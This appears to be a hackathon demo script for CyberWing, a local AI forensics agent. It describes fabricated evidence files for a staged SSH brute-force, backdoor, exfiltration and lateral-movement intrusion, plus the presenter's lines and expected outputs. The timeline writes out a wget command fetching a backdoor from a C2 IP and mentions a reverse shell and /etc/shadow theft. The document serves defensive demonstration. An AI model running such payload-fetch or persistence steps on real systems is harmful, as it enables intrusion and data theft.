# 🛡️ CyberWing Demo Evidence Files
## Hackathon Demo Script — What to upload & what to say

---

## FILES IN THIS FOLDER

| File | Type | What it contains |
|------|------|-----------------|
| `auth.log` | Linux auth log | SSH brute force → credential success → privilege escalation → backdoor → lateral movement |
| `network_traffic.csv` | Network flow data | Brute force flows, C2 beacons, reverse shell, data exfiltration, lateral movement |
| `webserver_access.log` | Apache access log | Recon scanning, SQL injection attempts, API abuse, malware download, C2 beacons |
| `malware_iocs.txt` | Threat intel report | IOCs, file hashes, MITRE ATT&CK TTPs, legal sections, recommendations |

---

## ATTACK STORY (tell this to judges)

This is a **real-world style APT intrusion** against a Chennai fintech company:

```
02:14 IST  →  SSH brute force begins from 185.220.101.45 (Tor exit node, Russia)
              18+ usernames tried in 40 seconds — classic dictionary attack

02:16 IST  →  webadmin account CRACKED
              Attacker logs in, immediately escalates to root via sudo

02:16 IST  →  Backdoor downloaded from 94.102.49.190 (C2 server, Germany)
              wget http://94.102.49.190/payload/x86_64/backdoor.sh

02:17 IST  →  Persistence established
              New root-level user "svcaccount01" created (UID=0)
              Cron job set to beacon every 5 minutes

02:17 IST  →  DATA EXFILTRATION begins
              12MB MySQL customer database → C2 server
              SSH private key stolen → used for lateral movement
              
02:18 IST  →  Evidence tampering — logs wiped
              attacker tries to cover tracks

09:45 IST  →  Attacker returns via backdoor SSH key
              Reverse shell opened on port 4444
              Internal network scan (nmap) targeting 10.0.1.0/24

09:47 IST  →  LATERAL MOVEMENT
              Backdoor deployed to 3 internal servers
              
09:51 IST  →  /etc/shadow exfiltrated (all password hashes)
              Total data stolen: ~24MB customer PII + credentials
```

**Attacker IPs:** 185.220.101.45 (brute force), 94.102.49.190 (C2/exfil), 91.240.118.172, 45.142.212.100

---

## DEMO FLOW (step by step)

### Step 1 — Upload auth.log first
Say: *"I'm uploading an SSH authentication log from a compromised production server."*

Then type: **"Analyze this log for suspicious activity and identify the attack pattern"**

Watch the agent stream THINK → ACT → OBSERVE steps live.

Expected output:
- 18+ failed logins from 185.220.101.45 detected
- Successful login for "webadmin" flagged
- Privilege escalation via sudo identified
- Backdoor download command found
- Lateral movement commands detected
- Risk score: CRITICAL (85-95/100)

---

### Step 2 — Upload network_traffic.csv
Say: *"Now let me add the network flow data."*

Then type: **"What data was exfiltrated and where did it go?"**

Expected output:
- C2 server 94.102.49.190 identified
- Data exfiltration flows (12MB+ to Germany IP)
- Reverse shell connection on port 4444
- Lateral movement to internal IPs 10.0.1.10, 10.0.1.11, 10.0.1.20
- C2 beacon pattern (every 5 min) highlighted

---

### Step 3 — Upload malware_iocs.txt
Say: *"Here's the threat intelligence report with IOCs."*

Then type: **"Generate a complete investigation report with legal references"**

Expected output:
- Full PDF + DOCX report downloads
- IOC table with all IPs, hashes, domains
- MITRE ATT&CK techniques mapped
- IT Act + IPC sections automatically matched
- Recommendations listed

---

### Step 4 — Privacy Shield demo (if time permits)
Toggle Privacy Shield ON.

Say: *"Watch this — Phi-3 will anonymize all the real IPs and hashes before anything goes online. The C2 server IP 94.102.49.190 becomes a fake RFC 5737 address. Real evidence stays on this machine."*

Type: **"Give me an enhanced analysis of the lateral movement technique"**

---

### Step 5 — Follow-up question (killer demo moment)
Type: **"What Indian laws apply to this breach and what FIR sections should we file?"**

Expected: IT Act 66, 66B, 66C, 43, 72 + IPC 420, 379 + CERT-In notification requirement

---

## KEY LINES FOR JUDGES

*"Every single piece of analysis happens on this laptop. No cloud. No API. Phi-3 runs locally via Ollama."*

*"The Privacy Shield is the unique part — Phi-3 anonymizes the evidence before any online model sees it. The C2 server IP, the hash values, the usernames — all replaced with mock data first."*

*"This isn't a chatbot wrapper. Python is doing real log parsing, real IOC extraction, real risk scoring. The LLM only narrates."*

*"Download this PDF — Chennai Cyber Wing letterhead, risk score 93/100 CRITICAL, 12 IOCs, IT Act sections automatically matched. That's a real investigation report."*

---

## RISK SCORE GUIDE (what to expect)

Uploading `auth.log` alone → **~75-85 CRITICAL**
Adding `network_traffic.csv` → **~88-95 CRITICAL**  
Adding `malware_iocs.txt` → **~92-98 CRITICAL**

This is the perfect score range — high enough to be impressive, grounded in actual evidence.

---

*CyberWing v1.0 — Chennai Cyber Wing AI Agent*
*Evidence files created for CyberHack v4 demonstration*
